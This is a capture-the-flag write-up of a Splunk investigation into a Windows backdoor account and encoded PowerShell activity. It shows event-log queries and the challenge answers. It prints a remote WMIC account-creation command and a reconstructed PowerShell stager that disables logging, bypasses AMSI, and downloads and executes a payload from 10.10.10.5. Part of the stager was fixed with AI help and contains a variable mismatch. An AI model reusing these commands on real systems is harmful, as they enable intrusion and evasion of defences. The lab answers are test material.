# Investigating with Splunk – Windows Backdoor Detection & PowerShell Threat Hunting

## TryHackMe

## **Scenario**

A SOC analyst identified anomalous activities across several Windows systems. Initial investigation suggested that an attacker had gained unauthorized access to multiple hosts and successfully established persistence by creating a backdoor user account.

The SOC team collected Windows event logs from suspected systems and ingested them into Splunk for investigation. The objective is to identify the compromised hosts, investigate account creation and registry modifications, detect remote user creation, examine suspicious login attempts, and trace malicious PowerShell execution.

## **Alert**

**Windows Backdoor Account & Suspicious PowerShell Activity Alert:** Anomalous Windows security events detected across multiple hosts, indicating potential unauthorized account creation and persistence.

Log analysis revealed suspicious registry modifications associated with a newly created backdoor account, login attempts using the account, and encoded PowerShell execution that initiated an external web request.

Immediate investigation required to identify compromised hosts, determine the attacker's persistence mechanism, investigate PowerShell activity, and assess potential command-and-control communication.

## Tools Used

- Splunk
- CyberChef
- Google search engine

## Given Files

```jsx
Logs of the endpoint server 
```

## Challenge Questions

1.How many events were collected and Ingested in the index **main**?

```jsx
index="main"
```

The earliest event was on 5/11/22 10:32:18 PM and the latest event was on 5/11/22 10:32:19 PM

```jsx
index=main | sort _time | head 1
index=main | sort -_time | head 1
```

<img width="640" height="287" alt="Screenshot 2026-11-26 214139" src="https://github.com/user-attachments/assets/9688997f-a008-4ad4-94e5-3b11605ac66e" />

Answer: 12,256 events

---

2.On one of the infected hosts, the adversary was successful in creating a backdoor user. What is the new username?
To find out which user is been newly created i used **EventID 4720** (user account creation). 

```jsx
index=main EventID=4720
```

The attacker created new user account to maintain the persistence in the windows system. The new user account name “**A1berto**” was created by the user **James.** 

The account was created on 5/11/22 10:32:18 PM in the **Hostname: Micheal.Beaven** in the account domain name **WORKSTATION6**

<img width="639" height="296" alt="Screenshot 2026-11-26 215212" src="https://github.com/user-attachments/assets/5db99421-c5ed-457c-8119-b34fd99679a8" />

```jsx
net user /add A1berto paw0rd1 on 2022-05-11 22:32:18
```

So the **Micheal.Beaven** was the infected host

Answer: A1berto

---

3.On the same host, a registry key was also updated regarding the new backdoor user. What is the full path of that registry key?

In the question they have mentioned that the Same host **Micheal.Beaven** had the register key updated when creating a new backdoor user.

```jsx
index=main Hostname="Micheal.Beaven" "A1berto" EventID=13
| table _time Image TargetObject Details
```

**Event ID 13** in Windows depends on the event source most commonly Sysmon (registry value changes). The registry was updated on 2022-05-11 22:32:18

<img width="640" height="294" alt="Screenshot 2026-11-26 223958" src="https://github.com/user-attachments/assets/95ad3e8e-9fe0-4340-bd3a-0aae5b8f7375" />

Answer: HKLM\SAM\SAM\Domains\Account\Users\Names\A1berto

---

4.Examine the logs and identify the user that the adversary was trying to impersonate.
The adversary was trying to impersonate the user **Alberto** with the fake user name “**A1berto**” adding “1” instead of letter “l“ in it . There is the actual Cybertees\Alberto User 

```jsx
index=main 
|  stats count by User
```

<img width="640" height="295" alt="Screenshot 2026-11-26 231647" src="https://github.com/user-attachments/assets/ccb9ac63-e07a-4dcd-ac60-aaa9248ce2de" />

Answer: Alberto

---

5.What is the command used to add a backdoor user from a remote computer?

Windows **Event ID 4688** ("A new process has been created") 

```jsx
index=main EventID=4688 "A1berto"
```

The command was executed on 2022-05-11 22:32:18

```jsx
"C:\windows\System32\Wbem\WMIC.exe" /node:WORKSTATION6 process call create "net user /add A1berto paw0rd1"
```

<img width="640" height="287" alt="Screenshot 2026-11-26 232815" src="https://github.com/user-attachments/assets/a76a5aab-20e6-498c-97d3-c7075e42382a" />

Answer: C:\windows\System32\Wbem\WMIC.exe" /node:WORKSTATION6 process call create "net user /add A1berto paw0rd1

---

6.How many times was the login attempt from the backdoor user observed during the investigation?
To find out how many time did the adversary tried to login, I have used the Event ID 4625 to find out any failed login attempts , also check the Event ID 4624 to find any successfully login attempts.

```jsx
index=main EventID=4625 OR EventID=4624 "A1berto" 
```

There where zero attempts made by the adversary 

<img width="636" height="290" alt="Screenshot 2026-11-26 233340" src="https://github.com/user-attachments/assets/0a7d5ca9-5800-4b7a-9a9a-b367671f6a53" />

Answer: 0

---

7.What is the name of the infected host on which suspicious Powershell commands were executed?

To find the infected host name , i check who has more event ID.

```jsx
index=main EventID=1 
| stats count by Hostname
```

**James.browne** as the more event counts and i have to confirm that whether he ran a suspicious PowerShell commands. The suspicious PowerShell command ran on 2022-05-11 22:32:18

```jsx
 index=main "powershell" User="Cybertees\\James"
| table _time host User Image ParentImage CommandLine
```

<img width="638" height="293" alt="Screenshot 2026-11-27 113046" src="https://github.com/user-attachments/assets/0c88e3c8-f73c-47b9-b196-b4d78c4b0a86" />

Also while viewing the raw event detail i found that the command was encoded.

```jsx
index=main "powershell" User="Cybertees\\James"
```

<img width="640" height="293" alt="Screenshot 2026-11-27 113445" src="https://github.com/user-attachments/assets/aa9b7aa0-5671-474f-b71d-de2d53fb939f" />

Answer: James.browne

---

8.PowerShell logging is enabled on this device. How many events were logged for the malicious PowerShell execution?

The primary Event IDs for PowerShell logging are **4104** (Script Block Logging) and **4103** (Module Logging), along with **800** (Pipeline Execution Details). 

There is no event id 4104 so i used 4103 , and there is 74 events where occurred when i filtered with the infected host name. But the answer seems to be wrong.

```jsx
index=main EventID=4103 Hostname="James.browne" 
```

So i have tried it without the infected host name. And there where 79 Events.

```jsx
index=main EventID=4103
```

Answer: 79

---

9.An encoded Powershell script from the infected host initiated a web request. What is the full URL?

Form the previous collect the encoded PowerShell command , Also used AI (Gemini) to correct the PowerShell code 

```jsx
# 1. Disable PowerShell Logging & AMSI (Antivirus/EDR Evasion)
if ($PSVersionTable.PSVersion.Major -ge 3) {
    $11BD = [Ref].Assembly.GetType('System.Management.Automation.Utils')."GetField"('cachedGroupPolicySettings', 'NonPublic,Static')
    
    if ($11BD8) {
        $A18E1 = $11BD8.GetValue($null)
        if ($A18E1['ScriptBlockLogging']) {
            $A18E1['ScriptBlockLogging']['EnableScriptBlockLogging'] = 0
            $A18E1['ScriptBlockLogging']['EnableScriptBlockInvocationLogging'] = 0
        }
        $VAL = [Collections.Generic.Dictionary[String, System.Object]]::new()
        $VAL.Add('EnableScriptBlockLogging', 0)
        $VAL.Add('EnableScriptBlockInvocationLogging', 0)
        $A18E1['HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging'] = $VAL
    } else {
        [ScriptBlock]."GetField"('signatures', 'NonPublic,Static').SetValue($null, (New-Object Collections.Generic.HashSet[String]))
    }

    # Bypass AMSI (Antimalware Scan Interface)
    $Ref = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
    $Ref.GetField('amsiInitFailed', 'NonPublic,Static').SetValue($null, $true)
}

# 2. Configure Web Client & Proxy Settings
[System.Net.ServicePointManager]::Expect100Continue = 0
$7a6eD = New-Object System.Net.WebClient
$u = 'Mozilla/5.0 (Windows NT 6.1; WOW64; Trident/7.0; rv:11.0) like Gecko'
$7a6eD.Headers.Add('User-Agent', $u)
$7a6eD.Headers.Add("Cookie", "KuUzuid=VmeKV5dekg9y7k/tlFFA8b2AaIs=")

$7a6eD.Proxy = [System.Net.WebRequest]::DefaultWebProxy
$7a6eD.Proxy.Credentials = [System.Net.CredentialCache]::DefaultNetworkCredentials
$Script:Proxy = $7a6eD.Proxy

# 3. Decode C2 Server URL (Base64 -> UTF-16LE = "http://10.10.10.5")
$ser = $([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('aAB0AHQAcAA6AC8ALwAxADAALgAxADAALgAxADAALgA1AA==')))
$t = '/news.php'

# 4. Define RC4 Decryption Routine & Key
$K = [System.Text.Encoding]::ASCII.GetBytes('qm.@)5y?XxuSA-=VD467*|OLWB~rn8^I')
$R = {
    $D, $K = $Args
    $S = 0..255
    0..255 | % {
        $J = ($J + $S[$_] + $K[$_ % $K.Count]) % 256
        $S[$_], $S[$J] = $S[$J], $S[$_]
    }
    $D | % {
        $I = ($I + 1) % 256
        $H = ($H + $S[$I]) % 256
        $S[$I], $S[$H] = $S[$H], $S[$I]
        $_ -bxor $S[($S[$I] + $S[$H]) % 256]
    }
}

# 5. Download, Decrypt, and Execute Next Stage in Memory
$Data = $7a6eD.DownloadData($ser + $t)
$iv = $Data[0..3]
$Data = $Data[4..$Data.Length]
-join [Char[]](& $R $Data ($iv + $K)) | IEX
```

I decoded it in the cyber chef tool. 

<img width="512" height="298" alt="Screenshot 2026-11-27 130224" src="https://github.com/user-attachments/assets/07ad8d84-b86d-4a25-b6a3-990dac2f28d4" />

In that they are encoded base64 string. after decoding that and the same time i defang the URL hxxp[://]10[.]10[.]10[.]5/news[.]php , and also add the path to the news.php file.

```jsx
$ser=$([TeXT.ENCodiNG]::UnicodE.GetStriNG([CoNVeRT]::FroMBASe64StRInG('aAB0AHQAcAA6AC8ALwAxADAALgAxADAALgAxADAALgA1AA==')));
$t='/news.php';
```

Answer: hxxp[://]10[.]10[.]10[.]5/news[.]php

---

## **MITRE ATT&CK Mapping**

| Tactic / Stage | Technique ID | Technique |
| --- | --- | --- |
| Reconnaissance |  |  |
| Resource Development |  |  |
| Initial Access |  |  |
| Execution | T1059.001 | PowerShell |
| Persistence | T1136.001 | Create Account: Local Account |
| Privilege Escalation |  |  |
| Defense Impairment | T1562.001 | Impair Defenses: Disable or Modify Tools |
| Credential Access |  |  |
| Discovery |  |  |
| Lateral Movement | T1021.003 | Remote Services: Distributed Component Object Model *(not established by the evidence)* |
| Collection |  |  |
| Command and Control | T1071.001 | Application Layer Protocol: Web Protocols |
| Exfiltration |  |  |
| Impact |  |  |

**Evidence and mapping notes**

1. **Execution – T1059.001 (PowerShell):** Encoded PowerShell was executed on `James.browne`. The script decoded a URL, downloaded data using `System.Net.WebClient`, and executed the retrieved content using `IEX`.

2. **Persistence – T1136.001 (Create Account: Local Account):** Event ID 4720 recorded creation of the backdoor account `A1berto`. The account was created using `net user /add`.

3. **Defense Impairment – T1562.001 (Impair Defenses):** The PowerShell script attempted to disable PowerShell Script Block Logging and AMSI. This is evidence of an attempt to impair security controls.

4. **Command and Control – T1071.001 (Web Protocols):** The script initiated an HTTP web request to `10.10.10.5/news.php`. This demonstrates HTTP communication, although the evidence does not establish what data was exchanged or whether a persistent C2 channel was established.

---

### DONE BY

#### RUTHRAN-SEC
